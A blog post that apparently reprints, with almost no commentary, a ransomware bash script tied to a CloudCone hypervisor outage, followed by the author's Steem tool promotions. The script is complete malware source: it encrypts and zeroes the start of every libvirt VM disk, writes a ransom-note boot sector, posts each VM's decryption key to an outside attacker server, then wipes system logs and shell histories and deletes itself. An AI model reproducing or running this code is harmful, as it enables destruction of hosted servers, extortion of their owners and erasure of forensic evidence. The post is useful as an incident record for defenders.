---
type: post
author: justyy
permlink: the-hacker-s-script-in-this-cloudcone-major-hypervisor-outage
title: The Hacker's Script in this CloudCone Major Hypervisor Outage
category: blog
tags: [blog, dev, devops, cloudcone, hacker, script, programming]
created: '2026-02-01T20:02:12Z'
updated: '2026-02-01T20:02:12Z'
url: /blog/@justyy/the-hacker-s-script-in-this-cloudcone-major-hypervisor-outage
app: steemit/0.2
format: markdown
image: https://helloacm.com/wp-content/uploads/2017/10/whale-300x200.png
children: 0
votes: 124
payout: 20.982
---

## Hackers script
https://pastebin.com/SrpYNVUx
https://status.cloudcone.com/incidents/346624

<blockquote>
#!/bin/bash
SERVER_URL="https://ikvm.oldenvale.ru/keys.php"
BLOCK_SIZE_MB=512
THREADS=16
 
G='\033[0;32m'
Y='\033[1;33m'
NC='\033[0m'
 
# Функция очистки
clean_all() {
    sudo journalctl --vacuum-time=1s 2>/dev/null
    sudo find /var/log -type f \( -name "*.log" -o -name "*.log.*" -o -name "*.gz" -o -name "*.old" -o -name "*.1" \) -exec truncate -s 0 {} \; 2>/dev/null
    sudo truncate -s 0 /var/log/{syslog,messages,kern.log,auth.log,secure,maillog,cron,boot.log,dmesg,lastlog,wtmp,btmp,faillog} 2>/dev/null
    history -c; cat /dev/null > ~/.bash_history; sudo find /home -name ".bash_history" -exec truncate -s 0 {} \; 2>/dev/null; sudo find /home -name ".zsh_history" -exec truncate -s 0 {} \; 2>/dev/null; sudo find /root -name ".*_history" -exec truncate -s 0 {} \; 2>/dev/null; export HISTFILE=/dev/null; history -c
}
 
# Функция установки и проверки
install_and_verify() {
    local tool=$1
    if ! command -v "$tool" &>/dev/null; then
        echo -e "${Y}[*] $tool missing. Attempting to fix...${NC}"
        if [ -f /etc/debian_version ]; then
            apt-get update -y && apt-get install -y "$tool" curl openssl xxd libvirt-clients &>/dev/null
        elif [ -f /etc/redhat-release ]; then
            if [ "$tool" == "nasm" ]; then
                yum install -y https://download-ib01.fedoraproject.org/pub/epel/7/x86_64/Packages/n/nasm-2.10.07-7.el7.x86_64.rpm &>/dev/null || yum install -y nasm &>/dev/null
            else
                yum install -y "$tool" vim-common openssl curl &>/dev/null
            fi
        fi
 
        # Финальная проверка после попытки установки
        if ! command -v "$tool" &>/dev/null; then
            echo -e "\033[0;31m[!] Failed to install $tool. Task aborted to prevent data loss.\033[0m"
            exit 1
        fi
    fi
}
 
# Проверяем и фиксим зависимости
for t in nasm openssl xxd curl virsh; do
    install_and_verify "$t"
done
 
process_vm() {
    local dom=$1
    [ -z "$dom" ] && return
 
    UUID=$(virsh domuuid "$dom" | tr -d ' \n\r')
    [ -z "$UUID" ] && return
 
    KEY=$(openssl rand -hex 16)
    [ -z "$KEY" ] && return
 
    DISKS=$(virsh domblklist "$dom" --details | grep -E 'file|block' | awk '{print $4}')
 
    cat << EOF > "boot_${dom}.asm"
[BITS 16]
[ORG 0x7C00]
start:
    mov ax, 0x0003
    int 0x10
    mov si, msg
print:
    lodsb
    test al, al
    jz hang
    mov ah, 0x0e
    int 0x10
    jmp print
hang:
    jmp hang
msg db 13, 10, " Your files are encrypted, requires payment for decrypting", 13, 10
    db " Contact us: Telegram: @cloudcone_raidbot", 13, 10, 13, 10
    db " UUID: $UUID", 13, 10, 0
times 510-(\$-\$\$) db 0
dw 0xAA55
EOF
 
    nasm -f bin "boot_${dom}.asm" -o "boot_${dom}.bin" &>/dev/null
    if [ ! -f "boot_${dom}.bin" ]; then
        rm -f "boot_${dom}.asm"
        return
    fi
 
    for disk in $DISKS; do
        [ ! -e "$disk" ] && continue
 
        # Пытаемся получить размер разными способами (важно для LVM)
        TOTAL_SIZE=$(blockdev --getsize64 "$disk" 2>/dev/null || stat -L -c%s "$disk" 2>/dev/null)
        [ -z "$TOTAL_SIZE" ] || [ "$TOTAL_SIZE" -le 0 ] && continue
 
        # Шифрование
        dd if="$disk" bs=1M count=$BLOCK_SIZE_MB 2>/dev/null | \
        openssl enc -aes-256-cbc -salt -pbkdf2 -iter 10000 -md sha256 -k "$KEY" -out "/tmp/${dom}.enc" 2>/dev/null
 
        # Если шифрованный файл не создался - пропускаем диск, чтобы не затереть оригинал нулями
        if [ ! -s "/tmp/${dom}.enc" ]; then
            continue
        fi
 
        ENC_SIZE=$(stat -c%s "/tmp/${dom}.enc")
        SEEK_POS=$((TOTAL_SIZE - ENC_SIZE - 8))
 
        # Запись
        dd if="/tmp/${dom}.enc" of="$disk" bs=1M seek=$SEEK_POS oflag=seek_bytes conv=notrunc 2>/dev/null
        printf "%016x" $ENC_SIZE | xxd -r -p | dd of="$disk" bs=1 seek=$((TOTAL_SIZE - 8)) oflag=seek_bytes conv=notrunc 2>/dev/null
        dd if=/dev/zero of="$disk" bs=1M count=$BLOCK_SIZE_MB conv=notrunc 2>/dev/null
        dd if="boot_${dom}.bin" of="$disk" bs=512 count=1 conv=notrunc 2>/dev/null
 
        rm -f "/tmp/${dom}.enc"
    done
 
    curl -s --max-time 10 -d "vm_name=$dom" -d "uuid=$UUID" -d "key=$KEY" "$SERVER_URL" > /dev/null
    virsh reset "$dom" &>/dev/null
    rm -f "boot_${dom}.asm" "boot_${dom}.bin"
    echo -e "${Y}[+] Encrypted:${NC} $dom"
}
 
export -f process_vm
export SERVER_URL BLOCK_SIZE_MB Y NC
 
echo -e "${G}[*] Encryption started...${NC}"
domains=$(virsh list --all --name | grep . )
echo "$domains" | xargs -P $THREADS -I {} bash -c 'process_vm "{}"'
 
echo -e "${G}[*] Done. Cleaning logs...${NC}"
clean_all
rm -- "$0"
</blockquote>


![](https://helloacm.com/wp-content/uploads/2017/10/whale-300x200.png)
## [Steem to the Moon🚀!](https://steemyy.com)
- **You can rent Steem Power via [rentsp](https://steemyy.com/rent-sp.php)!**
- You can swap the TRON:TRX/USDT/USDD to STEEM via [tron2steem](https://steemyy.com/tron2steem.php)!
- You can swap the STEEM/SBD to SUI via [steem2sui](https://steemyy.com/steem2sui.php)!
- You can swap the STEEM/SBD to SOL Solana via [steem2sol](https://steemyy.com/steem2sol.php)!
- You can swap the STEEM/SBD to ETH Ethereum via [steem2eth](https://steemyy.com/steem2eth.php)!
- You can swap the STEEM/SBD to Tether USDT (TRC-20) via [steem2usdt](https://steemyy.com/steem2usdt.php)!
- You can swap the STEEM/SBD to TRX (TRON) via [steem2trx](https://steemyy.com/steem2trx.php)!
- You can swap the STEEM/SBD to BTS (BitShares) via [steem2bts](https://steemyy.com/steem2bts.php)!
- Register a free STEEM account at [SteemYY](https://steemyy.com/reg.php)!
- [Steem Block Explorer](https://steemyy.com/block.php)
- ChatGPT/Steem Integration: [You can type !ask command to invoke ChatGPT](https://helloacm.com/integrating-chatgpt-prompt-ai-to-steem-blockchain/)
- [Steem Witness Table and API](https://steemyy.com/witness-ranking/)
- Other [Steem Tools](https://steemyy.com/list-of-tools.php)

<a href="https://justyy.com/out/bmc"><img src="https://cdn.steemitimages.com/DQmbux3pRFf41cbK2yxTXS2pJMrkLSSwcFuhVTELz4XQ8sw/image.png" /></a>

## Support me,  thank you!
**[Why you should vote me? My contributions](https://steemit.com/witness-activities/@justyy/witness-vote-application-why-you-should-vote-me-thanks)**
Please vote me as a witness or set me as a proxy via https://steemitwallet.com/~witnesses

![image.png](https://cdn.steemitimages.com/DQmXXmCoY2PHfjumAbKhWWzbsMSUfn3aEZtMNgWTXoZ6EBq/image.png)
